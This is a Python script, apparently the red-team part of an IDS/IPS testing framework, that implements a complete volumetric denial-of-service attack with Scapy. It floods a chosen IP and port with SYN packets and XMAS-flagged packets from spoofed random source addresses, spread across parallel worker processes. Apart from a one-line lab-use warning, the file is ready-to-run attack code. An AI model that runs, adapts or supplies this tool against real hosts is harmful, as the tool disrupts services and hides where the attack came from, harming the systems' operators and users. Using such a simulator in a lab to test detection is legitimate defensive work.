"""
packet_attack.py - Volumetric Attack Simulator (SYN Flood + Malformed Packets)
Part of: Lightweight Python IDS/IPS & Threat Simulation Framework
Role: Red Team | Layer: Network (L3/L4)

Usage:
    sudo python packet_attack.py --target 10.0.0.4 --port 80 --count 5000
    sudo python packet_attack.py --target 10.0.0.4 --port 443 --count 10000 --workers 8 --mode both
"""

import argparse
import logging
import multiprocessing
import os
import sys
import time
from datetime import datetime, timezone
from typing import Literal

from scapy.layers.inet import IP, TCP
from scapy.sendrecv import send
from scapy.volatile import RandIP, RandShort

# Logging setup - structured output, no hardcoded paths
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%dT%H:%M:%S",
)
logger = logging.getLogger(__name__)

AttackMode = Literal["syn", "malformed", "both"]




# Attack primitives

def _build_syn_packet(target_ip: str, target_port: int) -> IP:
    """
    Construct a single spoofed SYN packet.
    RandIP() generates a random source IP per call - IP Spoofing evasion.
    RandShort() randomises the source port, mimicking botnet behaviour.
    """
    return (
        IP(src=RandIP(), dst=target_ip) # IP Spoofing
        / TCP(
            sport=RandShort(),  #random source port
            dport=target_port,
            flags="S",   # SYN flag only
            seq=int(RandShort()),
        )
    )


def _build_malformed_packet(target_ip: str, target_port: int) -> IP:
    """
    Construct a TCP packet with FIN+PSH+URG flags set simultaneously.
    This is a Christmas Tree / XMAS packet - used to probe IDS/IPS detection
    capabilities and trigger stateful firewall anomaly alerts.
    """
    return (
        IP(src=RandIP(), dst=target_ip)
        / TCP(
            sport=RandShort(),
            dport=target_port,
            flags="FPU",  # XMAS flags
        )
    )



# Worker - runs inside each subprocess

def _attack_worker(
    target_ip: str,
    target_port: int,
    packet_count: int,
    mode: AttackMode,
    worker_id: int,
) -> None:
    """
    Single worker process responsible for sending `packet_count` packets.
    Each worker is independent - no shared state, no GIL contention.
    
    """
    sent = 0
    try:
        for _ in range(packet_count):
            if mode == "syn":
                pkt = _build_syn_packet(target_ip, target_port)
            elif mode == "malformed":
                pkt = _build_malformed_packet(target_ip, target_port)
            else:  # "both" - alternate to vary the traffic signature
                pkt = (
                    _build_syn_packet(target_ip, target_port)
                    if _ % 2 == 0
                    else _build_malformed_packet(target_ip, target_port)
                )
            send(pkt, verbose=0)
            sent += 1
    except Exception as exc:  # noqa: BLE001
        logger.error("[Worker %d | PID %d] Unexpected error: %s", worker_id, os.getpid(), exc)
    finally:
        logger.info(
            "[Worker %d | PID %d] Finished - packets sent: %d",
            worker_id,
            os.getpid(),
            sent,
        )



# Orchestrator
def launch_attack(
    target_ip: str,
    target_port: int,
    total_packets: int,
    workers: int,
    mode: AttackMode,
) -> None:
    """
    Distribute `total_packets` evenly across `workers` child processes.
    """
    if workers < 1:
        raise ValueError("--workers must be >= 1")

    packets_per_worker = total_packets // workers
    remainder = total_packets % workers

    logger.warning(
        " ATTACK STARTED:  target=%s:%d | mode=%s | total=%d | workers=%d",
        target_ip,
        target_port,
        mode,
        total_packets,
        workers,
    )
    start_ts = time.monotonic()

    processes: list[multiprocessing.Process] = []
    for i in range(workers):
        # Give the last worker any leftover packets from integer division
        count = packets_per_worker + (remainder if i == workers - 1 else 0)
        p = multiprocessing.Process(
            target=_attack_worker,
            args=(target_ip, target_port, count, mode, i),
            daemon=True,
        )
        processes.append(p)
        p.start()

    for p in processes:
        p.join()

    elapsed = time.monotonic() - start_ts
    pps = total_packets / elapsed if elapsed > 0 else 0

    # Structured summary - SIEM-ready JSON line
    import json
    summary = {
        "event": "attack_completed",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "target": f"{target_ip}:{target_port}",
        "mode": mode,
        "total_packets": total_packets,
        "workers": workers,
        "duration_seconds": round(elapsed, 2),
        "packets_per_second": round(pps, 1),
    }
    print(json.dumps(summary))
    logger.info("ATTACK COMPLETED: duration=%.2fs | pps=%.1f", elapsed, pps)



# CLI entry point

def _parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Red Team - Volumetric Attack Simulator (SYN Flood / XMAS)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  sudo python packet_attack.py --target 10.0.0.4 --port 80 --count 5000\n"
            "  sudo python packet_attack.py --target 10.0.0.4 --port 443 --count 10000 "
            "--workers 8 --mode both\n\n"
            "WARNING: Use only in authorised lab environments."
        ),
    )
    parser.add_argument("--target", required=True, help="Destination IP address")
    parser.add_argument("--port", type=int, required=True, help="Destination TCP port")
    parser.add_argument(
        "--count",
        type=int,
        default=1000,
        help="Total number of packets to send (default: 1000)",
    )
    parser.add_argument(
        "--workers",
        type=int,
        default=multiprocessing.cpu_count(),
        help="Number of parallel processes (default: CPU count)",
    )
    parser.add_argument(
        "--mode",
        choices=["syn", "malformed", "both"],
        default="syn",
        help="Attack mode: syn| malformed | both (default: syn)",
    )
    return parser.parse_args()


def _validate_port(port: int) -> None:
    if not (1 <= port <= 65535):
        logger.error("Invalid port number: %d. Must be 1-65535.", port)
        sys.exit(1)


def _validate_ip(ip: str) -> None:
    import re
    pattern = r"^\d{1,3}(\.\d{1,3}){3}$"
    if not re.match(pattern, ip):
        logger.error("Invalid IP address format: '%s'", ip)
        sys.exit(1)
    octets = ip.split(".")
    if any(int(o) > 255 for o in octets):
        logger.error("IP address out of range: '%s'", ip)
        sys.exit(1)


if __name__ == "__main__":
    # Scapy requires raw socket access - root/Administrator privileges needed
    if os.geteuid() != 0:
        logger.error("This script must be run as root (sudo).")
        sys.exit(1)

    args = _parse_args()
    _validate_ip(args.target)
    _validate_port(args.port)


    # Guard: multiprocessing entry point must be protected on all platforms
    multiprocessing.freeze_support()

    launch_attack(
        target_ip=args.target,
        target_port=args.port,
        total_packets=args.count,
        workers=args.workers,
        mode=args.mode,
    )
